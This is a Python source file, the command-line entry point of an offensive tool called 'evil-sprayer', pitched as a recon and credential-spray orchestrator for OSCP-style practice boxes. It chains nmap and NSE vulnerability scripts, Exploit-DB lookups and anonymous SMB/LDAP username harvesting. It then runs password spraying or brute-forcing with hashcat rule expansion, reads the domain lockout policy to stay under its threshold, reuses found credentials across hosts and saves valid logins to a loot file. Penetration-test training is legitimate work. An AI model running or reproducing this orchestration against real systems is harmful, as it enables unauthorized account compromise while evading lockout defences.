"""evil-sprayer command-line entry point.

All ten stages are wired: 1) escalating nmap scan, 2) dynamic NSE discovery +
searchsploit, 3) banner service-ID, 4) username harvesting, 5) quick wins,
6) credential spray/brute engine, 7) lockout-policy-aware spraying, 8) hashcat
rules, 9) resume/loot, 10) report.
"""
from __future__ import annotations

import argparse
import os
import sys

from . import __version__
from .attack.checkers import CHECKERS
from .attack.engine import Policy, SprayEngine, Target
from .attack.lockout import describe, fetch_policy, safe_max_tries
from .enrich import searchsploit
from .enrich.nse import discover_for_host, execute, load_script_db
from .harvest.users import harvest
from .loot import load_state, save_state, write_valid_creds
from .model import Finding, HostResult
from .attack.checkers import CredResult
from .quickwins import quick_wins
from .report import Report, render_markdown, render_summary
from .rules import apply_rules, load_rules
from .scan.banner import identify_host
from .scan.nmap_scan import NmapNotFound, escalating_scan


def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(
        prog="evil-sprayer",
        description="Recon + credential-spray orchestrator for OSCP-style boxes.",
    )
    p.add_argument("target", nargs="?", help="IP, hostname, or CIDR to scan")
    p.add_argument("--version", action="version",
                   version=f"evil-sprayer {__version__}")
    p.add_argument("-p", "--ports", default=None,
                   help="Restrict to these ports (nmap syntax, e.g. 22,80,443)")
    p.add_argument("--stealth", action="store_true",
                   help="Do not run discovered vuln/intrusive scripts; only list "
                        "them with the exact nmap command.")
    p.add_argument("--thorough", action="store_true",
                   help="Also run the service-wide vuln/enum scripts, not just "
                        "the product-specific ones.")
    p.add_argument("--nse-brute", action="store_true",
                   help="Surface NSE *-brute scripts (listed only; they bypass "
                        "the anti-lockout engine).")
    p.add_argument("--run", action="store_true",
                   help="Actually execute the discovered 'run' NSE scripts "
                        "(off by default: discovery only).")
    p.add_argument("--no-sploit", action="store_true",
                   help="Skip the local searchsploit (Exploit-DB) lookup.")
    p.add_argument("--no-banner", action="store_true",
                   help="Skip raw-socket banner grabbing for unknown services.")
    p.add_argument("--no-harvest", action="store_true",
                   help="Skip username harvesting (SMB/RPC/LDAP) even if those "
                        "ports are open.")
    p.add_argument("--domain", default="",
                   help="AD domain (helps LDAP harvesting build the base DN).")
    p.add_argument("--no-quickwins", action="store_true",
                   help="Skip anonymous-access and default-credential checks.")
    p.add_argument("-o", "--output", default=None,
                   help="Write the full Markdown report to this file.")

    g = p.add_argument_group("credential attack (Stage 6)")
    g.add_argument("-u", "--users", default=None,
                   help="Username, comma-list, or file. Defaults to harvested users.")
    g.add_argument("-P", "--passwords", default=None,
                   help="Password, comma-list, or file. Required to spray.")
    g.add_argument("--rules", default=None,
                   help="Hashcat .rule file to expand the password list.")
    g.add_argument("--brute", action="store_true",
                   help="User-outer brute mode (default is lockout-safe spray).")
    g.add_argument("--delay", type=float, default=0.0,
                   help="Seconds between attempts (anti-lockout throttle).")
    g.add_argument("--max-tries", type=int, default=None,
                   help="Max attempts per username (lockout guard).")
    g.add_argument("--no-reuse", action="store_true",
                   help="Do not spray found creds across other targets.")
    g.add_argument("--auto-lockout", action="store_true",
                   help="Read the domain lockout policy (nxc --pass-pol) and "
                        "auto-cap attempts/user safely under the threshold.")
    g.add_argument("--session", default=None,
                   help="State file: resume a prior run and save progress to it "
                        "(skips already-tried pairs).")
    g.add_argument("--loot", default=None,
                   help="Write valid credentials to this file (+ .json sidecar).")
    return p


def _print_ports(h: HostResult) -> None:
    for port in h.open_ports:
        print(f"  {port}")
        for cpe in port.service.cpes:
            print(f"      cpe: {cpe}")
        for s in port.scripts:
            first = s.output.strip().splitlines()[0] if s.output.strip() else ""
            if first:
                print(f"      [{s.id}] {first}")


def _enrich(h: HostResult, args, db) -> list[Finding]:
    collected: list[Finding] = []
    actions = discover_for_host(
        h, db, stealth=args.stealth, include_brute=args.nse_brute,
        run_all_vuln=args.thorough,
    )
    run_actions = [a for a in actions if a.action == "run"]
    list_actions = [a for a in actions if a.action == "list"]

    if run_actions:
        verb = "Running" if args.run else "Would run"
        print(f"\n  NSE — {verb} {len(run_actions)} targeted script(s):")
        for a in run_actions:
            print(f"    [{a.port}] {a.script}  ({a.reason})")

    if list_actions:
        print(f"\n  NSE — {len(list_actions)} recommended (not run). Examples:")
        for a in list_actions[:12]:
            print(f"    {a.command}   # {a.reason}")
        if len(list_actions) > 12:
            print(f"    ... and {len(list_actions) - 12} more (use --thorough to run)")

    if args.run and run_actions:
        print("\n  NSE results:")
        for f in execute(run_actions):
            mark = "!!" if f.kind == "vuln" else "  "
            print(f"    {mark} [{f.port}/{f.source}] {f.detail}")
            collected.append(f)

    if not args.no_sploit:
        findings = searchsploit.search_host(h)
        if findings:
            print(f"\n  searchsploit (Exploit-DB) — {len(findings)} hit(s):")
            for f in findings:
                edb = f.data.get("edb_id", "")
                print(f"    EDB-{edb}: {f.detail}")
            collected.extend(findings)
    return collected


_SMB_PORTS = {139, 445}
_LDAP_PORTS = {389, 636, 3268, 3269}


def _quickwins(h: HostResult) -> list[Finding]:
    qw = quick_wins(h)
    if not qw.findings:
        return []
    print("\n  Quick wins:")
    for f in qw.findings:
        if f.kind == "default-creds":
            print(f"    !! [{f.port}/{f.service}] {f.detail}")
        elif f.kind == "anonymous-access":
            print(f"    !! [{f.port}/{f.service}] {f.detail}")
        elif f.kind == "default-creds-todo":
            print(f"    -> [{f.port}/{f.service}] {f.detail}")
    return qw.findings


def _harvest(h: HostResult, args) -> list[str]:
    open_nums = {p.port for p in h.open_ports}
    has_smb = bool(open_nums & _SMB_PORTS)
    has_ldap = bool(open_nums & _LDAP_PORTS)
    if not (has_smb or has_ldap):
        return []
    print("\n  Harvesting usernames (anonymous SMB/RPC/LDAP)...")
    res = harvest(h.address, domain=args.domain,
                  try_rid=has_smb, try_rpc=has_smb, try_ldap=has_ldap)
    if not res.users:
        print("    no usernames recovered (null/anon access likely denied)")
        return []
    dom = f" [domain: {res.domain}]" if res.domain else ""
    print(f"    {len(res.users)} user(s) via {', '.join(res.sources)}{dom}:")
    print("      " + ", ".join(res.users[:30])
          + (f" ... (+{len(res.users) - 30})" if len(res.users) > 30 else ""))
    return res.users


def _load_list(value: str | None) -> list[str]:
    """Interpret a CLI value as a file of lines, else a comma-separated list."""
    if not value:
        return []
    if os.path.isfile(value):
        with open(value, encoding="utf-8", errors="replace") as fh:
            return [ln.rstrip("\n") for ln in fh if ln.strip()]
    return [v for v in value.split(",") if v]


def _targets_for(hosts: list[HostResult]) -> list[Target]:
    targets: list[Target] = []
    for h in hosts:
        for port in h.open_ports:
            svc = port.service.name.lower()
            if svc in CHECKERS:
                targets.append(Target(h.address, port.port, svc))
    return targets


def _auto_lockout(hosts: list[HostResult], users: list[str],
                  passwords: list[str], current_max: int | None) -> int | None:
    """Read the domain lockout policy and return a safe max-tries/user.
    Keeps an explicit --max-tries if the user already set one (uses the lower)."""
    smb_host = next((h.address for h in hosts for p in h.open_ports
                     if p.port in _SMB_PORTS), None)
    if smb_host is None:
        print("[*] --auto-lockout: no SMB host to query policy from.", file=sys.stderr)
        return current_max
    # Try null session first; fall back to the first harvested/supplied cred.
    u, pw = ("", "")
    pol = fetch_policy(smb_host)
    if pol is None and users and passwords:
        u, pw = users[0], passwords[0]
        pol = fetch_policy(smb_host, username=u, password=pw)
    if pol is None:
        print("[*] --auto-lockout: could not read password policy (need a valid "
              "low-priv cred?). Spraying with your --max-tries as-is.", file=sys.stderr)
        return current_max
    print(f"[*] Lockout policy: {describe(pol)}")
    safe = safe_max_tries(pol)
    if safe is None:
        return current_max
    # Respect the tighter of the discovered-safe cap and any explicit --max-tries.
    return safe if current_max is None else min(current_max, safe)


def _attack(hosts: list[HostResult], users: list[str], args) -> list[CredResult]:
    passwords = _load_list(args.passwords)
    if not passwords:
        print("\n[*] No --passwords given; skipping credential attack. "
              "(Recon/quick-wins only.)", file=sys.stderr)
        return []
    if args.rules:
        base = len(passwords)
        passwords = apply_rules(passwords, load_rules(args.rules))
        print(f"[*] Rules: expanded {base} -> {len(passwords)} password candidates",
              file=sys.stderr)
    if not users:
        print("\n[!] No usernames (none given and none harvested); cannot spray.",
              file=sys.stderr)
        return []
    targets = _targets_for(hosts)
    if not targets:
        print("\n[!] No sprayable services found.", file=sys.stderr)
        return []

    max_tries = args.max_tries
    if args.auto_lockout:
        max_tries = _auto_lockout(hosts, users, passwords, max_tries)

    policy = Policy(delay=args.delay, max_tries_per_user=max_tries)
    engine = SprayEngine(policy=policy)
    if args.session and load_state(engine, args.session):
        print(f"[*] Resumed session {args.session} "
              f"({engine.stats.attempts} prior attempts, "
              f"{len(engine.found)} creds).", file=sys.stderr)
    mode = "brute" if args.brute else "spray"
    svc_list = ", ".join(sorted({t.service for t in targets}))
    print(f"\n[*] Credential {mode}: {len(users)} user(s) x {len(passwords)} "
          f"password(s) against {len(targets)} target(s) [{svc_list}]")
    if args.delay or args.max_tries:
        print(f"    anti-lockout: delay={args.delay}s "
              f"max-tries/user={args.max_tries}", file=sys.stderr)

    try:
        engine.spray(targets, users, passwords, mode=mode)
        if not args.no_reuse and engine.found:
            engine.reuse(targets)
    finally:
        # Persist progress even on Ctrl-C, so --session can resume it.
        if args.session:
            save_state(engine, args.session)

    if engine.found:
        print(f"\n[+] VALID CREDENTIALS ({len(engine.found)}):")
        for r in engine.found:
            print(f"    {r.host}:{r.port}/{r.service}  {r.username}:{r.password or '<blank>'}")
        if args.loot:
            n = write_valid_creds(engine.found, args.loot)
            print(f"[*] Wrote {n} cred(s) to {args.loot} (+ .json)", file=sys.stderr)
    else:
        print("\n[-] No valid credentials found.")
    s = engine.stats
    print(f"    attempts={s.attempts} valid={s.valid} "
          f"skipped(dedup={s.skipped_dedup}, solved={s.skipped_solved}, "
          f"lockout={s.skipped_lockout})", file=sys.stderr)
    return engine.found


def cmd_scan(target: str, args) -> int:
    extra: tuple[str, ...] = ()
    if args.ports:
        extra = ("-p", args.ports)
    print(f"[*] Scanning {target} (escalating nmap ladder)...", file=sys.stderr)
    try:
        hosts = escalating_scan(target, extra=extra)
    except NmapNotFound as e:
        print(f"[!] {e}", file=sys.stderr)
        return 2

    db = load_script_db()
    identified: list[HostResult] = []
    findings: list[Finding] = []
    harvested: list[str] = []
    domain = args.domain
    seen_users: set[str] = set()
    for h in hosts:
        if not args.no_banner and h.open_ports:
            h = identify_host(h)
        identified.append(h)
        state = "up" if h.up else "down"
        name = f" ({h.hostname})" if h.hostname else ""
        print(f"\n{h.address}{name} — {state}  [scan stage: {h.scan_stage}]")
        if not h.open_ports:
            print("  no open ports found")
            continue
        _print_ports(h)
        if db:
            findings += _enrich(h, args, db)
        if not args.no_quickwins:
            findings += _quickwins(h)
        if not args.no_harvest:
            for u in _harvest(h, args):
                if u.lower() not in seen_users:
                    seen_users.add(u.lower())
                    harvested.append(u)

    # Stage 6: credential attack across all discovered targets.
    users = _load_list(args.users) or harvested
    creds = _attack(identified, users, args)

    # Stage 10: final report.
    report = Report(hosts=identified, findings=findings, creds=creds,
                    harvested_users=harvested, domain=domain)
    print(render_summary(report))
    if args.output:
        with open(args.output, "w", encoding="utf-8") as fh:
            fh.write(render_markdown(report))
        print(f"[*] Full report written to {args.output}", file=sys.stderr)
    return 0


def main(argv: list[str] | None = None) -> int:
    parser = build_parser()
    args = parser.parse_args(argv)
    if not args.target:
        parser.print_help()
        return 1
    return cmd_scan(args.target, args)


if __name__ == "__main__":
    raise SystemExit(main())
